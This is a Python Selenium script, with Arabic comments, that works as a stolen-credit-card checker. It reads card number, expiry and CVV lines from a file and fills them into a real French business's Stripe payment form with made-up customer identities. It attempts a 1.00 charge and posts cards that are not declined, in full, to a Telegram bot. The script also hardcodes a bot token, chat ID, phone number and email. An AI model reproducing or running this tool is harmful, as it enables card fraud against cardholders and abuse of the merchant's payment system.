import time
import os
import random
import requests
from selenium import webdriver
from selenium.webdriver.chrome.service import Service
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.common.by import By

TOKEN = "6629494142:AAH28Xbc5VBbHrWHik2H-a08Z3uhvP7zZmY"
ID = "5343064159"
CHROME = "/data/data/com.termux/files/usr/bin/chromium"
DRIVER = "/data/data/com.termux/files/usr/bin/chromedriver"

DATA_POOL = [
    {"name": "Julien Morel", "addr": "25 Rue de la Loge", "city": "Montpellier", "zip": "34000", "car": "Renault Clio"},
    {"name": "Sophie Bernard", "addr": "10 Rue du Faubourg", "city": "Montpellier", "zip": "34070", "car": "Peugeot 208"},
    {"name": "Lucas Petit", "addr": "5 Avenue de la Liberté", "city": "Montpellier", "zip": "34090", "car": "Citroen C3"}
]

def send_msg(text):
    try:
        url = f"https://api.telegram.org/bot{TOKEN}/sendMessage"
        requests.post(url, data={"chat_id": ID, "text": text, "parse_mode": "Markdown"})
    except: pass

def process_card(card_line):
    os.system("pkill -9 chromium && pkill -9 chromedriver")
    time.sleep(2)

    try:
        c_num, c_mon, c_year, c_cvv = card_line.split('|')
    except:
        print(f"[-] سطر غير صحيح: {card_line}")
        return

    print(f"[*] جاري فحص: {c_num}")

    opts = Options()
    opts.binary_location = CHROME
    opts.add_argument('--headless')
    opts.add_argument('--no-sandbox')
    opts.add_argument('--disable-dev-shm-usage')
    opts.add_argument('--window-size=1080,1920')

    global driver
    driver = webdriver.Chrome(service=Service(DRIVER), options=opts)

    try:
        driver.get("https://lunel-depannage.fr/asp-payment-box/?product_id=11836")
        time.sleep(12)

        p = random.choice(DATA_POOL)

        # إدخال المبلغ 1.00
        driver.execute_script("""
            var amt = document.querySelector('input.asp-amount-input') || document.getElementsByTagName('input')[0];
            if(amt) {
                amt.value = '1.00';
                amt.dispatchEvent(new Event('input', { bubbles: true }));
                amt.dispatchEvent(new Event('change', { bubbles: true }));
            }
        """)

      
        inputs = driver.find_elements(By.TAG_NAME, "input")
        found_first_amt = False
        for inp in inputs:
            if not inp.is_displayed(): continue
            placeholder = (inp.get_attribute("placeholder") or "").lower()
            inp_type = inp.get_attribute("type")

            if "téléphone" in placeholder or "phone" in placeholder:
                inp.send_keys("+213550228354")
            elif inp_type == "email":
                inp.send_keys("srver.dz@gmail.com")
            elif "nom" in placeholder:
                inp.send_keys(p["name"])
            elif "ville" in placeholder:
                inp.send_keys(p["city"])
            elif "postal" in placeholder:
                inp.send_keys(p["zip"])
            elif "adresse" in placeholder:
                inp.send_keys(p["addr"])
            elif "marque" in placeholder:
                inp.send_keys(p["car"])
            elif inp_type == "text":
                if not found_first_amt:
                    found_first_amt = True
                    continue
                if not inp.get_attribute("value"):
                    inp.send_keys("LUNEL ASSISTANCE")

        driver.execute_script("document.querySelector('input[type=\"checkbox\"]').click();")
        time.sleep(2)

        iframe = driver.find_element(By.CSS_SELECTOR, "iframe[name^='__privateStripeFrame']")
        driver.switch_to.frame(iframe)
        driver.find_element(By.NAME, "cardnumber").send_keys(c_num)
        driver.find_element(By.NAME, "exp-date").send_keys(c_mon + c_year[-2:])
        driver.find_element(By.NAME, "cvc").send_keys(c_cvv)
        driver.switch_to.default_content()

        time.sleep(2)
    
        driver.execute_script("""
            var btn = document.querySelector('button.asp-stripe-payment-btn') ||
                      Array.from(document.querySelectorAll('button')).find(b => b.innerText.includes('Payer'));
            if (btn) { btn.click(); }
        """)

       
        time.sleep(10)

     
        try:
         
            response_text = driver.execute_script("return document.body.innerText;")

       
            reject_keywords = ["declined", "refusée", "incorrect", "invalid", "échec", "error"]

            if any(word in response_text.lower() for word in reject_keywords):
             
                print(f"[-] المردود: مرفوضة ({c_num})")
              
                if "declined" in response_text.lower():
                    print(" > Reason: Your card was declined.")
            else:
  
                print(f"[+] مبروك! احتمال نجاح للبطاقة: {c_num}")
                send_msg(f"✅ *بـطـاقـة مـقـبـولـة!* \n\n`{c_num}|{c_mon}|{c_year}|{c_cvv}`\n\nالرد الظاهر: {response_text[:100]}...")

        except:
            print(f"[!] لم يتم تحديد الرد للبطاقة {c_num}")

    except Exception as e:
        print(f"[-] خطأ برمي: {e}")
    finally:
        driver.quit()

if __name__ == "__main__":
    if os.path.exists("visa.txt"):
        with open("visa.txt", "r") as f:
            cards = f.read().splitlines()
        for card in cards:
            if card.strip():
                process_card(card.strip())
                time.sleep(1)
    else:
        print("[-] ملف visa.txt غير موجود!")
